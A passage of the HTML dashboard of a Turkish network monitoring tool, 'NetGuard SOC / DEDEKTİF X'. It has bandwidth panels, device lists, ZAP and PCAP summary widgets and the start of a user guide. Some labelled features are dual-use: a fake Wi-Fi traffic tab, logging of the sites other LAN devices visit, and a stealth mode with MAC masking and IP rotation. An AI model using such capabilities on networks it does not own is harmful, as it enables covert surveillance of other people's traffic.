.tm-group-head{display:flex;justify-content:space-between;align-items:center;margin-bottom:10px;cursor:pointer;user-select:none}
.tm-group-title{font-size:12.5px;font-weight:700;color:var(--text);display:flex;align-items:center;gap:8px}
.tm-group-meta{font-size:11px;color:var(--muted);font-family:'JetBrains Mono',Consolas,monospace}
.tm-grid{display:grid;grid-template-columns:repeat(auto-fill,minmax(58px,1fr));gap:6px}
.tm-tile{position:relative;background:#0c1424;border:1px solid #24324d;border-radius:7px;padding:6px 4px;text-align:center;cursor:pointer;transition:transform .12s,border-color .12s,box-shadow .12s;user-select:none}
.tm-tile:hover{transform:translateY(-2px);border-color:var(--cyan);box-shadow:0 4px 12px rgba(56,189,248,0.2);z-index:2}
.tm-tile.selected{border-color:var(--cyan);box-shadow:0 0 0 2px rgba(56,189,248,0.45)}
.tm-tile.st-active{background:#0d2320;border-color:rgba(52,211,153,0.45)}
.tm-tile.st-own{background:#0b2a42;border-color:var(--cyan)}
.tm-tile.st-watch{background:#1f224b;border-color:var(--indigo)}
.tm-tile.st-throttle{background:#30250d;border-color:var(--amber)}
.tm-tile.st-block{background:#38141f;border-color:var(--red)}
.tm-tile.st-passive{background:#0b111e;border-color:#1e293b;opacity:0.55}
.tm-tile.dimmed{opacity:0.15}
.tm-oct{font-family:'JetBrains Mono',Consolas,monospace;font-size:11px;font-weight:700;color:var(--text);line-height:1.1}
.tm-sub{font-size:9px;color:var(--muted);white-space:nowrap;overflow:hidden;text-overflow:ellipsis;margin-top:2px}
.sim-banner{background:rgba(251,191,36,0.10);border:1px solid rgba(251,191,36,0.32);color:var(--amber);font-size:11.5px;padding:7px 12px;border-radius:9px;margin-bottom:10px;display:none;align-items:center;justify-content:space-between;gap:10px}
@media(max-width:1100px){.topo-shell{grid-template-columns:1fr}.topo-inspector{max-height:none}}

/* --- CANLI AĞ HARİTASI TAM ODAK MODU --- */
body.topo-focus-mode .kpi-grid{display:none}
body.topo-focus-mode .main{padding:16px 24px 18px}
body.topo-focus-mode .topbar{margin:-16px -24px 14px;padding:12px 24px}
body.topo-focus-mode #tab-topology .panel{padding:14px 16px;margin-bottom:0}
body.topo-focus-mode #tab-topology .panel-head{margin-bottom:10px}
body.topo-focus-mode .topo-controls{margin-bottom:8px}
body.topo-focus-mode .topo-breadcrumb{margin-bottom:8px}
body.topo-focus-mode .topo-stage{min-height:calc(100vh - 235px);height:calc(100vh - 235px)}
body.topo-focus-mode .topo-stage canvas{height:100%}
body.topo-focus-mode .topo-matrix{height:calc(100vh - 235px)}
body.topo-focus-mode .topo-inspector{max-height:calc(100vh - 235px);height:calc(100vh - 235px)}
@media(max-width:1100px){
  body.topo-focus-mode .topo-stage{min-height:520px;height:520px}
  body.topo-focus-mode .topo-inspector{height:auto;max-height:none}
}
</style>
</head>
<body>

<aside class="sidebar">
  <div class="brand">
    <div class="brand-icon">NG</div>
    <div class="brand-info">
      <div class="brand-head">
        <span class="brand-title">NetGuard SOC</span>
        <span class="brand-ver">v5.0</span>
      </div>
      <div class="brand-sub">Rogue AP & DPI Merkezi</div>
    </div>
  </div>

  <div class="nav-section-lbl">Menü</div>
  <nav class="nav">
    <div class="nav-item active" data-tab="overview" tabindex="0" title="Genel Bakış">
      <span class="nav-text"><svg class="ico" viewBox="0 0 24 24"><rect x="3" y="3" width="7" height="9" rx="1.5"/><rect x="14" y="3" width="7" height="5" rx="1.5"/><rect x="14" y="12" width="7" height="9" rx="1.5"/><rect x="3" y="16" width="7" height="5" rx="1.5"/></svg><span class="nav-label">Genel Bakış</span></span>
    </div>
    <div class="nav-item" data-tab="devices" tabindex="0" title="Cihazlar & Kontrol">
      <span class="nav-text"><svg class="ico" viewBox="0 0 24 24"><rect x="2" y="3" width="20" height="14" rx="2"/><line x1="8" y1="21" x2="16" y2="21"/><line x1="12" y1="17" x2="12" y2="21"/></svg><span class="nav-label">Cihazlar & Kontrol</span></span>
      <span class="nav-badge" id="navDevCount">0</span>
    </div>
    <div class="nav-item" data-tab="focus" tabindex="0" title="Cihaz Odak & Analiz">
      <span class="nav-text"><svg class="ico" viewBox="0 0 24 24"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/><line x1="12" y1="2" x2="12" y2="4"/><line x1="12" y1="20" x2="12" y2="22"/><line x1="2" y1="12" x2="4" y2="12"/><line x1="20" y1="12" x2="22" y2="12"/></svg><span class="nav-label">Cihaz Odak</span></span>
      <span class="nav-badge" id="navFocusBadge">ODAK</span>
    </div>
    <div class="nav-item" data-tab="rogue" tabindex="0" title="Sahte Wi-Fi Cihaz & Trafik">
      <span class="nav-text"><svg class="ico" viewBox="0 0 24 24"><path d="M5 12.55a11 11 0 0 1 14.08 0"/><path d="M1.42 9a16 16 0 0 1 21.16 0"/><path d="M8.53 16.11a6 6 0 0 1 6.95 0"/><circle cx="12" cy="20" r="1"/></svg><span class="nav-label">Sahte Wi-Fi</span></span>
      <span class="nav-badge" id="navWifiBadge">KAPALI</span>
    </div>
<div class="nav-item" data-tab="dns" tabindex="0" title="Ziyaret Edilen Siteler">
      <span class="nav-text"><svg class="ico" viewBox="0 0 24 24"><circle cx="12" cy="12" r="10"/><line x1="2" y1="12" x2="22" y2="12"/><path d="M12 2a15.3 15.3 0 0 1 4 10 15.3 15.3 0 0 1-4 10 15.3 15.3 0 0 1-4-10 15.3 15.3 0 0 1 4-10z"/></svg><span class="nav-label">Ziyaret Edilen Siteler</span></span>
      <span class="nav-badge" id="navDnsCount">0</span>
    </div>
    <div class="nav-item" data-tab="topology" tabindex="0" title="Canlı Ağ Haritası">
      <span class="nav-text"><svg class="ico" viewBox="0 0 24 24"><circle cx="12" cy="12" r="2.5"/><circle cx="5" cy="6" r="2"/><circle cx="19" cy="6" r="2"/><circle cx="5" cy="18" r="2"/><circle cx="19" cy="18" r="2"/><line x1="6.7" y1="7.2" x2="10.1" y2="10.3"/><line x1="17.3" y1="7.2" x2="13.9" y2="10.3"/><line x1="6.7" y1="16.8" x2="10.1" y2="13.7"/><line x1="17.3" y1="16.8" x2="13.9" y2="13.7"/></svg><span class="nav-label">Canlı Ağ Haritası</span></span>
    </div>
    <div class="nav-item" data-tab="pings" tabindex="0" title="Gelen Pingler & IDS Savunma Alarmları">
      <span class="nav-text"><svg class="ico" viewBox="0 0 24 24"><path d="M10.29 3.86L1.82 18a2 2 0 0 0 1.71 3h16.94a2 2 0 0 0 1.71-3L13.71 3.86a2 2 0 0 0-3.42 0z"/><line x1="12" y1="9" x2="12" y2="13"/><line x1="12" y1="17" x2="12.01" y2="17"/></svg><span class="nav-label">Gelen Ping & IDS</span></span>
      <span class="nav-badge" id="navPingIdsBadge">0</span>
    </div>
    <div class="nav-item" data-tab="events" tabindex="0" title="Olay Günlüğü">
      <span class="nav-text"><svg class="ico" viewBox="0 0 24 24"><path d="M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z"/></svg><span class="nav-label">Olay Günlüğü</span></span>
      <span class="nav-badge" id="navEvCount">0</span>
    </div>
    <div class="nav-item" data-tab="audit" tabindex="0" title="Tüm Cihazlar Denetimi & Excel">
      <span class="nav-text"><svg class="ico" viewBox="0 0 24 24"><path d="M14 2H6a2 2 0 0 0-2 2v16a2 2 0 0 0 2 2h12a2 2 0 0 0 2-2V8z"/><polyline points="14 2 14 8 20 8"/><line x1="8" y1="13" x2="16" y2="13"/><line x1="8" y1="17" x2="16" y2="17"/></svg><span class="nav-label">Tüm Cihazlar & Excel</span></span>
      <span class="nav-badge" id="navAuditCount">0</span>
    </div>
    <div class="nav-item" data-tab="guide" tabindex="0" title="Kullanım Kılavuzu">
      <span class="nav-text"><svg class="ico" viewBox="0 0 24 24"><path d="M4 19.5A2.5 2.5 0 0 1 6.5 17H20"/><path d="M6.5 2H20v20H6.5A2.5 2.5 0 0 1 4 19.5v-15A2.5 2.5 0 0 1 6.5 2z"/><path d="M8 7h8M8 11h8"/></svg><span class="nav-label">Kullanım Kılavuzu</span></span>
    </div>
    <div class="nav-item" data-tab="terminal" tabindex="0" title="Panel Terminali">
      <span class="nav-text"><svg class="ico" viewBox="0 0 24 24"><polyline points="4 17 10 11 4 5"/><line x1="12" y1="19" x2="20" y2="19"/></svg><span class="nav-label">Terminal</span></span>
      <span class="nav-badge">CLI</span>
    </div>
  </nav>

  <div class="sys-box">
    <div class="sys-head"><span>Sistem Durumu</span><span class="c-cyan">LAN</span></div>
    <div class="sys-row"><span>Arayüz</span><span class="sys-val" id="sbIface">-</span></div>
    <div class="sys-row"><span>Alt Ağ</span><span class="sys-val" id="sbNet">-</span></div>
    <div class="sys-row"><span>Modem</span><span class="sys-val" id="sbGw">-</span></div>
    <div class="sys-row"><span>Bu PC</span><span class="sys-val" id="sbOwn">-</span></div>
    <div class="sys-row"><span>DPI Motoru</span><span class="sys-val" id="sbScapy">-</span></div>
    <div class="sys-row"><span>VPN Durumu</span><span class="sys-val" id="sbVpn">Kapalı</span></div>
    <div class="sys-row"><span>Çalışma Süresi</span><span class="sys-val c-cyan" id="sbUptime">00:00:00</span></div>
  </div>
</aside>

<main class="main">
  <div class="topbar">
    <div>
      <h1 class="page-title" id="pageTitle">Ağ İzleme, Sahte Wi-Fi ve Cihaz Analiz Merkezi</h1>
      <div class="page-sub" id="metaLine">Sistem verileri yükleniyor...</div>
    </div>
    <div class="top-actions">
      <button class="btn btn-ghost" id="btnStealthToggle" onclick="toggleStealthMode()" title="Ağda ping ve keşiflere karşı gizlen"><svg class="ico ico-sm" viewBox="0 0 24 24"><path d="M17.94 17.94A10.07 10.07 0 0 1 12 20c-7 0-11-8-11-8a18.45 18.45 0 0 1 5.06-5.94"/><path d="M9.9 4.24A9.12 9.12 0 0 1 12 4c7 0 11 8 11 8a18.5 18.5 0 0 1-2.16 3.19"/><line x1="1" y1="1" x2="23" y2="23"/></svg> Ağda Gizlen</button>
      <label class="toggle-lbl" title="Gizlenirken geçici MAC maskelemesi uygula"><input type="checkbox" id="stealthMacCheck"> MAC Maskele</label>
      <label class="toggle-lbl" title="Gizlenirken periyodik DHCP/IP yenilemesi dener"><input type="checkbox" id="stealthIpRotCheck"> Sürekli IP</label>
      <button class="btn btn-ghost" id="btnScanNow" onclick="triggerScan()"><svg class="ico ico-sm" viewBox="0 0 24 24"><polyline points="23 4 23 10 17 10"/><path d="M20.49 15a9 9 0 1 1-2.12-9.36L23 10"/></svg> Şimdi Tara</button>
      <a class="btn btn-ghost" href="/api/export_dns.csv"><svg class="ico ico-sm" viewBox="0 0 24 24"><path d="M21 15v4a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2v-4"/><polyline points="7 10 12 15 17 10"/><line x1="12" y1="15" x2="12" y2="3"/></svg> Site Raporu (CSV)</a>
      <a class="btn btn-ghost" href="/api/export_vulns.csv"><svg class="ico ico-sm" viewBox="0 0 24 24"><path d="M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z"/></svg> Zafiyet Raporu (CSV)</a>
      <div class="status-pill">
        <div class="dot" id="statusDot"></div>
        <span id="statusText">BAĞLANIYOR</span>
      </div>
    </div>
  </div>

  <!-- KPI ROW -->
  <div class="kpi-grid">
    <div class="kpi">
      <div class="kpi-lbl"><span>Bu PC İndirme</span><span class="c-green">↓ RX</span></div>
      <div class="kpi-val c-green" id="kpiDown">0.00 Mbps</div>
      <div class="kpi-sub" id="kpiDownSub">Zirve: 0.00 Mbps</div>
    </div>
    <div class="kpi">
      <div class="kpi-lbl"><span>Bu PC Yükleme</span><span class="c-cyan">↑ TX</span></div>
      <div class="kpi-val c-cyan" id="kpiUp">0.00 Mbps</div>
      <div class="kpi-sub" id="kpiUpSub">Zirve: 0.00 Mbps</div>
    </div>
    <div class="kpi">
      <div class="kpi-lbl"><span>Modem Gecikmesi</span><span>GW</span></div>
      <div class="kpi-val" id="kpiGw">-- ms</div>
      <div class="kpi-sub" id="kpiGwSub">Ölçülüyor...</div>
    </div>
    <div class="kpi">
      <div class="kpi-lbl"><span>İnternet Gecikmesi</span><span>WAN</span></div>
      <div class="kpi-val" id="kpiInet">-- ms</div>
      <div class="kpi-sub" id="kpiInetSub">Ölçülüyor...</div>
    </div>
    <div class="kpi">
      <div class="kpi-lbl"><span>Aktif Cihazlar</span><span class="c-violet">LAN</span></div>
      <div class="kpi-val c-violet" id="kpiDevs">0</div>
      <div class="kpi-sub" id="kpiDevsSub">Toplam kayıt: 0</div>
    </div>
    <div class="kpi">
      <div class="kpi-lbl"><span>Oturum Veri Toplamı</span><span>IO</span></div>
      <div class="kpi-val" id="kpiTot">0 B</div>
      <div class="kpi-sub" id="kpiTotSub">↑ 0 B · Bağlantı: 0</div>
    </div>
  </div>

  <!-- TAB 1: GENEL BAKIŞ -->
  <section class="section active" id="tab-overview">
    <div class="grid-2">
      <div class="panel">
        <div class="panel-head">
          <div>
            <h2 class="panel-title">Canlı Bant Genişliği (Mbps)</h2>
            <div class="panel-hint"><span class="c-green">● İndirme</span> &nbsp; <span class="c-cyan">● Yükleme</span> (Son 5 Dakika)</div>
          </div>
        </div>
        <canvas id="trafficChart"></canvas>
      </div>
      <div class="panel">
        <div class="panel-head">
          <div>
            <h2 class="panel-title">Ağ Gecikmesi / Ping (ms)</h2>
            <div class="panel-hint"><span class="c-cyan">● Modem</span> &nbsp; <span class="c-amber">● İnternet</span></div>
          </div>
        </div>
        <canvas id="pingChart"></canvas>
      </div>
    </div>

    <div class="panel">
      <div class="panel-head">
        <div>
          <h2 class="panel-title"><svg class="ico" viewBox="0 0 24 24"><polyline points="22 12 18 12 15 21 9 3 6 12 2 12"/></svg> Ağ Yoğunluğu, Hat Hız Testi & Trafik Doluluğu</h2>
          <div class="panel-hint" id="speedtestSummaryLine">Bu PC arayüz hızı ve isteğe bağlı tek seferlik hat hız testi (Speedtest)</div>
        </div>
        <div class="btn-group">
          <span class="mono c-cyan" id="speedtestResultBadge" style="font-size:12px">Hat Testi: -</span>
          <button class="btn btn-watch" id="btnRunSpeedtest" onclick="triggerSpeedtest()"><svg class="ico ico-sm" viewBox="0 0 24 24"><polygon points="13 2 3 14 12 14 11 22 21 10 12 10 13 2"/></svg> Hız Testi Başlat</button>
        </div>
      </div>
      <div class="density-grid">
        <div class="density-item">
          <div class="density-lbl">↓ İndirme Doluluğu <span class="mono c-green" id="densDownPct">0%</span></div>
          <div class="bar-track"><div class="bar-fill" id="densDownBar" style="width:0%"></div></div>
          <div class="density-sub" id="densDownSub">0.00 / 0.00 Mbps (zirveye göre)</div>
        </div>
        <div class="density-item">
          <div class="density-lbl">↑ Yükleme Doluluğu <span class="mono c-cyan" id="densUpPct">0%</span></div>
          <div class="bar-track"><div class="bar-fill" id="densUpBar" style="width:0%;background:linear-gradient(90deg,var(--cyan),var(--indigo))"></div></div>
          <div class="density-sub" id="densUpSub">0.00 / 0.00 Mbps (zirveye göre)</div>
        </div>
        <div class="density-item">
          <div class="density-lbl">📡 Toplam Ping İsteği</div>
          <div class="density-big mono" id="densPingCount">0</div>
          <div class="density-sub" id="densPingSub">Modem + İnternet · başarı oranı -</div>
        </div>
        <div class="density-item">
          <div class="density-lbl">🔗 Açık Bağlantı / İstek</div>
          <div class="density-big mono" id="densConnCount">0</div>
          <div class="density-sub">Anlık aktif soket sayısı</div>
        </div>
      </div>
    </div>

    <div class="grid-2">
      <div class="panel" style="margin-bottom:20px">
      <div class="panel-head" style="margin-bottom:10px">
        <div>
          <h2 class="panel-title"><svg class="ico" viewBox="0 0 24 24"><rect x="2" y="3" width="20" height="14" rx="2"/><line x1="8" y1="21" x2="16" y2="21"/><line x1="12" y1="17" x2="12" y2="21"/></svg> Ağdaki Cihaz Sayıları ve Tür Dağılımı</h2>
          <div class="panel-hint">Ping ve paket hareketine göre aktif/pasif ayrımı · Not: Firewall kapalı veya host adı yayınlanmayan cihazlarda laptop/PC ayrımı tahminidir</div>
        </div>
      </div>
      <div id="devTypeSummaryBox" style="display:flex;gap:8px;flex-wrap:wrap;align-items:center;font-size:12px"></div>
    </div>

    <div class="panel">
        <div class="panel-head">
          <h2 class="panel-title"><svg class="ico" viewBox="0 0 24 24"><path d="M8.5 14.5A2.5 2.5 0 0 0 11 12c0-1.38-.5-2-1-3-1.072-2.143-.224-4.054 2-6 .5 2.5 2 4.9 4 6.5 2 1.6 3 3.5 3 5.5a7 7 0 1 1-14 0c0-1.153.433-2.294 1-3a2.5 2.5 0 0 0 2.5 2.5z"/></svg> En Çok Veri Harcayan Cihazlar</h2>
          <span class="panel-hint">Anlık & Toplam Trafik</span>
        </div>
        <div class="bar-list" id="topTalkersBox"></div>
      </div>
      <div class="panel">
        <div class="panel-head">
          <h2 class="panel-title"><svg class="ico" viewBox="0 0 24 24"><circle cx="12" cy="12" r="10"/><line x1="2" y1="12" x2="22" y2="12"/><path d="M12 2a15.3 15.3 0 0 1 4 10 15.3 15.3 0 0 1-4 10 15.3 15.3 0 0 1-4-10 15.3 15.3 0 0 1 4-10z"/></svg> En Çok Ziyaret Edilen Platformlar</h2>
          <span class="panel-hint">Sadeleştirilmiş Site Analizi</span>
        </div>
        <div class="bar-list" id="topAppsBox"></div>
      </div>
    </div>

    <div class="grid-2">
      <div class="panel">
        <div class="panel-head">
          <div>
            <h2 class="panel-title">⏱️ Saatlik Kesinti, Gecikme & Hız Özeti</h2>
            <div class="panel-hint" id="outageSummaryHint">Oturum kararlılığı ve saat dilimi bazlı hız/kayıp analizi</div>
          </div>
          <span class="tag tag-on" id="outageStabilityBadge">%100 Kararlı</span>
        </div>
        <div class="bar-list" id="hourlyOutageBox"></div>
      </div>

      <div class="panel">
        <div class="panel-head">
          <div>
            <h2 class="panel-title">🤖 Cihaz Geliş / Gidiş & Site Otomasyonu</h2>
            <div class="panel-hint">Cihaz ağa bağlandığında, ayrıldığında veya siteye girdiğinde uyarı/webhook tetikleyin</div>
          </div>
        </div>
        <div class="toolbar" style="margin-bottom:10px">
          <input class="search-input" id="autoTargetInput" style="min-width:140px" placeholder="IP, MAC veya * (Tümü)">
          <select class="dev-select" id="autoTriggerSelect" style="min-width:130px;max-width:165px">
            <option value="join">Ağa Bağlandı</option>
            <option value="leave">Ağdan Ayrıldı</option>
            <option value="site">Site Ziyareti</option>
          </select>
          <select class="dev-select" id="autoActionSelect" style="min-width:130px;max-width:165px">
            <option value="alert">Panel Uyarısı</option>
            <option value="webhook">HTTP Webhook</option>
          </select>
          <input class="search-input" id="autoActionTargetInput" style="min-width:150px" placeholder="Site anahtar kelime veya Webhook URL">
          <button class="btn btn-norm" onclick="addAutoRule()">+ Kural Ekle</button>
        </div>
        <div class="feed" id="autoRulesList" style="max-height:220px"></div>
      </div>
    </div>

    <div class="grid-2">
      <div class="panel">
        <div class="panel-head">
          <h2 class="panel-title">Son Ziyaret Edilen Siteler (Temiz Görünüm)</h2>
          <span class="panel-hint">Arka plan telemetrileri filtrelendi</span>
        </div>
        <div class="feed" id="miniDnsFeed" style="max-height:280px"></div>
      </div>
      <div class="panel">
        <div class="panel-head">
          <h2 class="panel-title">Son Ağ ve Güvenlik Olayları</h2>
          <span class="panel-hint">logs/events.log</span>
        </div>
        <div class="feed" id="miniEventFeed" style="max-height:280px"></div>
      </div>
    </div>

    <div class="panel">
      <div class="panel-head">
        <div>
          <h2 class="panel-title">🛡️ Güvenli / İzole Ağ & Tor Proxy Denetleyici</h2>
          <div class="panel-hint" id="torStatusHint">Script çalıştırmadan başlık/TLS/güvenlik başlığı analizi ve yerel Tor SOCKS5 kontrolü</div>
        </div>
        <span class="tag tag-off" id="torProxyBadge">Tor Kapalı</span>
      </div>
      <div class="toolbar" style="margin-bottom:10px">
        <input class="search-input" id="safeBrowseUrlInput" placeholder="İncelenecek URL (örn: https://check.torproject.org veya https://example.com)">
        <label class="toggle-lbl"><input type="checkbox" id="safeBrowseTorCheck"> Tor Proxy (9050/9150)</label>
        <button class="btn btn-watch" onclick="runSafeBrowse()">🔍 Güvenli İncele</button>
      </div>
      <div id="safeBrowseResult" style="font-size:12px;color:var(--muted)">Bir adres girip <b>Güvenli İncele</b> butonuna basarak HTTPS, güvenlik başlıkları ve temiz metin özetini kontrol edebilirsiniz.</div>
    </div>
  <!-- Global threat telemetry: provider-hosted real-time visualization. -->
  <section class="panel" aria-label="Dünya siber tehdit haritası" id="dxWorldThreatPanel" style="margin-top:20px">
    <div class="panel-head">
      <div>
        <h2 class="panel-title">🌍 Dünya Siber Tehdit Haritası</h2>
        <div class="panel-hint">Kaspersky Cyberthreat Live Map · sağlayıcı kaynaklı küresel telemetri</div>
      </div>
      <a class="btn btn-ghost" href="https://cybermap.kaspersky.com/en/" target="_blank" rel="noopener noreferrer">Kaynağında aç ↗</a>
    </div>
    <div style="padding:0 14px 14px">
      <p style="font-size:12px;color:var(--muted);margin:0 0 10px">
        Bu harita Kaspersky tarafından gözlemlenen tehditleri görselleştirir; dünyadaki tüm saldırıları veya bu bilgisayara yönelik saldırıları göstermez. Verinin kapsamı, güncellenme sıklığı ve erişilebilirliği sağlayıcıya bağlıdır.
      </p>
      <iframe
        title="Kaspersky gerçek zamanlı küresel siber tehdit haritası"
        src="https://cybermap.kaspersky.com/en/widget/dynamic/dark"
        loading="lazy"
        referrerpolicy="no-referrer"
        sandbox="allow-scripts allow-same-origin allow-popups"
        style="display:block;width:100%;height:470px;min-height:320px;border:1px solid var(--border);border-radius:12px;background:#06080f"
      ></iframe>
      <p style="font-size:11px;color:var(--dim);margin:9px 0 0">
        Üçüncü taraf harita internet bağlantısı gerektirir. Ağ verileriniz Kaspersky'ye DEDEKTİF X tarafından gönderilmez; haritayı yükleyen tarayıcı ise doğrudan sağlayıcıyla bağlantı kurar. Görünmezse yukarıdaki kaynak bağlantısını kullanın.
      </p>
    </div>
  </section>
  <!-- Curated security tool references; read-only, no command execution. -->
  <section class="panel" id="dxToolRegistry" style="margin-top:18px" aria-label="Güvenlik araştırma araçları">
    <div class="panel-head"><div>
      <h2 class="panel-title">🧰 Güvenlik Test Araçları</h2>
      <div class="panel-hint">Kaynaklar, entegrasyon durumları ve test kapsamları · salt okunur katalog</div>
    </div><span class="tag tag-watch">Komut çalıştırmaz</span></div>
    <div class="feed" id="dxToolRegistryFeed" style="padding:12px">
      <span style="color:var(--muted)">Araç kataloğu yükleniyor...</span>
    </div>
  </section>
  <script>
  (async function () {
    const box = document.getElementById('dxToolRegistryFeed');
    if (!box) return;
    const escapeText = (x) => String(x == null ? '' : x).replace(/[&<>"']/g, (ch) => ({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[ch]));
    try {
      const res = await fetch('/api/security_tools', {cache:'no-store'});
      if (!res.ok) throw new Error('catalogue request failed');
      const data = await res.json();
      box.innerHTML = (data.tools || []).map(t =>
        '<div class="feed-item" style="display:flex;align-items:center;gap:10px;flex-wrap:wrap">' +
        '<a href="' + escapeText(t.url) + '" target="_blank" rel="noopener noreferrer" style="font-weight:700;color:var(--cyan)">' +
        escapeText(t.name) + '</a>' +
        '<span class="tag tag-off">' + escapeText(t.mode) + '</span>' +
        '<span class="site-dev">' + escapeText(t.description) + '</span></div>'
      ).join('');
    } catch(e) {
      box.textContent = 'Araç kataloğu okunamadı. Ağ analiz panelleri etkilenmez.';
    }
  })();
  </script>
  <!-- Web security assessment findings imported from a locally approved ZAP report. -->
  <section class="panel" id="dxWebAssessment" style="margin-top:18px">
    <div class="panel-head">
      <h2 class="panel-title">🛡️ Web Güvenlik Denetimi · ZAP</h2>
      <span class="panel-hint" id="dxZapStatus">Rapor kaynağı kontrol ediliyor</span>
    </div>
    <div class="feed" id="dxZapFindings" style="padding:12px"></div>
  </section>
  <script>
  (async function () {
    const box = document.getElementById('dxZapFindings');
    const badge = document.getElementById('dxZapStatus');
    if (!box || !badge) return;
    const esc = (x) => String(x == null ? '' : x).replace(/[&<>"']/g,
      (ch) => ({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[ch]));
    try {
      const r = await fetch('/api/zap_findings', {cache:'no-store'});
      if (!r.ok) throw new Error('HTTP ' + r.status);
      const result = await r.json();
      badge.textContent = !result.configured ? 'Yapılandırılmadı' :
        (result.ok ? String(result.findings.length) + ' bulgu' : 'Rapor okunamadı');
      box.innerHTML = (result.findings || []).slice(0, 30).map(f =>
        '<div class="feed-item"><span class="tag tag-watch">Risk: ' + esc(f.risk) +
        '</span><b>' + esc(f.name) + '</b><span class="site-dev">' + esc(f.site) +
        '</span></div>'
      ).join('') || '<div class="empty-state">İçe aktarılmış ZAP güvenlik bulgusu yok.</div>';
    } catch (_) {
      badge.textContent = 'Veri alınamadı';
      box.textContent = 'Web denetimi raporu yüklenemedi.';
    }
  })();
  </script>
  <!-- Local hotspot telemetry, never packet interception -->
  <section class="panel" id="dxHotspotTraffic" style="margin-top:18px">
    <div class="panel-head"><div>
      <h2 class="panel-title">📶 Hotspot Trafik İzleme</h2>
      <div class="panel-hint">Kendi bilgisayarındaki sanal ağ adaptörü · paket içeriği toplanmaz</div>
    </div><span class="panel-hint" id="dxHotspotTrafficStatus">Yükleniyor</span></div>
    <div id="dxHotspotTrafficValues" style="padding:12px 16px;color:var(--muted)">
      Adaptör bilgisi okunuyor...
    </div>
  </section>
  <script>
  (function () {
    const status = document.getElementById('dxHotspotTrafficStatus');
    const values = document.getElementById('dxHotspotTrafficValues');
    if (!status || !values) return;
    async function refreshHotspotTraffic() {
      try {
        const r = await fetch('/api/hotspot_traffic', {cache:'no-store'});
        if (!r.ok) throw new Error('HTTP ' + r.status);
        const data = await r.json();
        if (!data.active) {
          status.textContent = 'Pasif';
          values.textContent = 'Uygulama tarafından yönetilen aktif hotspot bulunamadı.';
          return;
        }
        if (!data.ok) {
          status.textContent = 'Ölçüm kullanılamıyor';
          values.textContent = 'Sanal adaptör trafik sayacı okunamadı: ' + String(data.error || 'unknown');
          return;
        }
        status.textContent = 'Canlı sayaç';
        const formatRate = n => ((Number(n) || 0) / 1024).toFixed(1) + ' KiB/sn';
        values.textContent = 'Giden: ' + formatRate(data.sent_bps) +
          ' · Gelen: ' + formatRate(data.recv_bps) +
          ' · Paket: ' + data.packets_sent + ' ↑ / ' + data.packets_recv + ' ↓' +
          ' · Adaptör: ' + data.interface;
      } catch (error) {
        status.textContent = 'Bağlantı hatası';
        values.textContent = 'Trafik sayacı API erişilemiyor.';
      }
    }
    refreshHotspotTraffic();
    setInterval(refreshHotspotTraffic, 3000);
  })();
  </script>
  <!-- Offline packet evidence summary; no live interception. -->
  <section class="panel" id="dxPcapSummary" style="margin-top:18px">
    <div class="panel-head"><div>
      <h2 class="panel-title">📁 PCAP İnceleme</h2>
      <div class="panel-hint">Yerel dosyadan gerçek paket protokol ve uç nokta istatistikleri</div>
    </div><span class="panel-hint" id="dxPcapStatus">Kontrol ediliyor</span></div>
    <div id="dxPcapValues" style="padding:12px 16px;color:var(--muted)">Kayıt özeti yükleniyor...</div>
  </section>
  <script>
  (async function () {
    const status = document.getElementById('dxPcapStatus');
    const output = document.getElementById('dxPcapValues');
    if (!status || !output) return;
    try {
      const r = await fetch('/api/pcap_summary', {cache:'no-store'});
      if (!r.ok) throw new Error('HTTP ' + r.status);
      const x = await r.json();
      if (!x.configured) {
        status.textContent = 'Dosya seçilmedi';
        output.textContent = 'DEDEKTIFX_PCAP_PATH ortam değişkeniyle analiz edilecek PCAP dosyasını belirleyin.';
        return;
      }
      if (!x.ok) {
        status.textContent = 'Okuma başarısız';
        output.textContent = 'PCAP dosyası açılamadı veya desteklenmeyen format: ' + String(x.error || 'bilinmiyor');
        return;
      }
      status.textContent = 'Özet hazır';
      const p = x.summary;
      const protocols = Object.entries(p.protocol_counts || {}).map(([name,n]) => name + ': ' + n).join(' · ');
      output.textContent = 'Paket: ' + p.packets + ' · Protokoller: ' + protocols +
        ' · Eksik kayıt: ' + p.incomplete_records +
        ' · Paket içerikleri saklanmıyor.';
    } catch (e) {
      status.textContent = 'API erişilemiyor';
      output.textContent = 'PCAP inceleme API bağlantısı kurulamadı.';
    }
  })();
  </script>
  </section>

  <!-- KULLANIM KILAVUZU: integrated, available offline -->
  <section class="section" id="tab-guide" aria-label="Kullanım Kılavuzu">
    <div class="panel" style="padding:22px">
      <div class="panel-head">
        <div><h2 class="panel-title">📘 DEDEKTİF X Kullanım Kılavuzu</h2>
        <div class="panel-hint">Kurulum, ağ analizi, güvenlik kontrolleri, raporlama ve sorun giderme</div></div>
        <button class="btn btn-norm" type="button" onclick="window.print()">Yazdır / PDF</button>
      </div>
      <div style="display:flex;flex-wrap:wrap;gap:9px;margin:15px 0">
        <a class="btn btn-ghost" href="#dx-guide-start">Başlangıç</a>
        <a class="btn btn-ghost" href="#dx-guide-devices">Cihazlar</a>
        <a class="btn btn-ghost" href="#dx-guide-ids">IDS / PCAP</a>
        <a class="btn btn-ghost" href="#dx-guide-hotspot">Hotspot</a>
        <a class="btn btn-ghost" href="#dx-guide-defense">Savunma</a>
        <a class="btn btn-ghost" href="#dx-guide-help">Sorun Giderme</a>
      </div>
      <article style="max-width:940px;line-height:1.8">
      <h3 id="dx-guide-start" style="color:var(--cyan)">1. Kurulum ve ilk açılış</h3>
      <p>Windows 11 ve Python 3.9+ kullanın. Proje klasöründe <code>baslat.bat</code> dosyasını çalıştırın veya PowerShell'de aşağıdaki komutları girin. Yönetici izni istenebilir.</p>
      <pre style="white-space:pre-wrap;background:var(--panel-2);padding:12px;border-radius:9px">python -m pip install -r requirements.txt
python net_monitor.py</pre>
      <p>Kontrol merkezi: <strong>http://127.0.0.1:8080</strong>. Güvenlik nedeniyle panel şu anda yalnızca yerel bilgisayardan açılır. Ağ yakalama için Npcap veya uygun adaptör gerekebilir.</p>
      <h3 id="dx-guide-devices" style="color:var(--cyan)">2. Cihazları inceleme</h3>
